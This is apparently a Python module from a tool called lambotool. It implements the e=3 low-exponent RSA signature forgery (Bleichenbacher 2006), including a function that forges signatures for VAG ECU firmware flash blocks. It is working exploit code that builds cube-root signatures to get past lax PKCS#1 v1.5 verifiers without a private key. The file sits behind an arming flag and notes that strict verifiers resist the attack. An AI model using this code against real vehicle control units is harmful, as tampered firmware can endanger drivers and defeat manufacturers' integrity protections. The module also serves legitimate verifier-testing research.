"""
lambotool.forge.e3
==================
The **e=3 low-exponent RSA signature forgery** (Bleichenbacher 2006 /
"BERserk" class), re-implemented clean-room from the public description.

It fabricates a signature whose cube ``s^3`` (taken mod the modulus, which for a
small enough value is just ``s^3``) begins with a *valid-looking* PKCS#1 v1.5
block — ``00 01 FF.. 00 || SHA-1 DigestInfo || hash`` — followed by arbitrary
low bytes. A verifier that parses the DigestInfo from the front and **ignores
the padding length and anything after the hash** accepts it; a **conformant**
verifier (full ``>= 8``-byte padding, hash flush to the end) rejects it. No
private key is used.

Honest scope: for a 1024-bit modulus with SHA-1 the construction fits at most a
few 0xFF padding bytes, so a verifier that enforces the PKCS#1 minimum of 8 is
**not** forgeable this way. Whether a given ECU bootloader is that lax is
**unconfirmed** — verify against a real signature oracle before relying on it.

Gated: forging requires explicit arming (:mod:`lambotool.forge.safety`).
"""

from __future__ import annotations

from typing import Optional

from .rsa import (
    SHA1_DIGESTINFO,
    SHA1_LEN,
    extract_sha1_lax,
    i2osp,
    icbrt,
    os2ip,
    vag_block_hash,
)
from .safety import require_forge_allowed


class ForgeError(RuntimeError):
    """Raised when a forgery cannot be constructed for the given parameters."""


def _build_forgery(digest: bytes, n_bytes: int, ff: int) -> bytes:
    """Pure cube-root construction (ungated). Returns an ``n_bytes`` signature
    ``s`` whose cube begins ``00 01 [FF*ff] 00 || DigestInfo || digest`` followed
    by garbage low bytes. Raises :class:`ForgeError` if no such cube fits (``ff``
    too large for the modulus width)."""
    if len(digest) != SHA1_LEN:
        raise ForgeError("digest must be a 20-byte SHA-1 value")
    if ff < 1:
        raise ForgeError("need at least one 0xFF padding byte")
    prefix = b"\x00\x01" + b"\xFF" * ff + b"\x00" + SHA1_DIGESTINFO + digest
    garbage = n_bytes - len(prefix)
    if garbage < 0:
        raise ForgeError("modulus too small to hold the PKCS#1 prefix")
    # Smallest value with these high bytes is prefix << garbage*8; the next cube at
    # or above it lands below (prefix+1) << garbage*8 as long as the cube spacing
    # (~3*s^2) is smaller than 2^(8*garbage) — true only for a few 0xFF bytes.
    low = os2ip(prefix) << (8 * garbage)
    s = icbrt(low)
    if s ** 3 < low:
        s += 1
    cube = s ** 3
    if cube.bit_length() > 8 * n_bytes:
        raise ForgeError(f"forgery overflowed the modulus width with ff={ff}")
    if i2osp(cube, n_bytes)[:len(prefix)] != prefix:
        raise ForgeError(
            f"no cube preserves the prefix with ff={ff} 0xFF byte(s) at this "
            "modulus size — use fewer (RSA-1024 / SHA-1 fits only a few; "
            "see max_ff())")
    return i2osp(s, n_bytes)


def forge_e3(digest: bytes, *, modulus: Optional[int] = None, n_bytes: int = 128,
             ff: int = 1, arm: bool = False) -> bytes:
    """Forge an e=3 signature carrying SHA-1 ``digest``. **Gated** — needs the
    forge enabled and ``arm=True`` (see :mod:`lambotool.forge.safety`).

    ``n_bytes`` is the modulus byte width (128 = RSA-1024). ``ff`` is the number
    of 0xFF padding bytes to place (only a few fit RSA-1024 / SHA-1 — see
    :func:`max_ff`; still far short of the conformant minimum of 8). With ``modulus``
    supplied the result is checked to satisfy ``s^3 < modulus`` (so the verifier
    sees ``s^3 mod n == s^3``). The returned signature is validated to pass the
    lax (non-conformant) verifier for ``digest`` before it is returned.
    """
    require_forge_allowed(arm=arm)
    sig = _build_forgery(digest, n_bytes, ff)
    cube = os2ip(sig) ** 3
    if modulus is not None and cube >= modulus:
        raise ForgeError("s^3 >= modulus; the forged block would wrap — reduce ff")
    if extract_sha1_lax(i2osp(cube, n_bytes)) != digest:
        raise ForgeError("internal: forged block failed the lax verifier self-check")
    return sig


def forge_vag_e3(block_no: int, length: int, data: bytes, *,
                 modulus: Optional[int] = None, n_bytes: int = 128,
                 ff: int = 1, arm: bool = False) -> bytes:
    """Forge a VAG flash signature for one block: hash =
    ``SHA1(BE32(block_no) || BE32(length) || data)``, then :func:`forge_e3`.
    ``length`` defaults to ``len(data)`` when passed as 0."""
    digest = vag_block_hash(block_no, length or len(data), data)
    return forge_e3(digest, modulus=modulus, n_bytes=n_bytes, ff=ff, arm=arm)


def max_ff(n_bytes: int = 128) -> int:
    """The most 0xFF padding bytes a forgery can carry at this modulus width with
    SHA-1 (a diagnostic; ~5 for RSA-1024 — still below the conformant minimum of
    8, which is why a strict verifier is not forgeable here). Returns 0 if none
    fits."""
    probe = b"\x11" * SHA1_LEN
    hi = 0
    for k in range(1, n_bytes):
        try:
            _build_forgery(probe, n_bytes, k)
        except ForgeError:
            break
        hi = k
    return hi
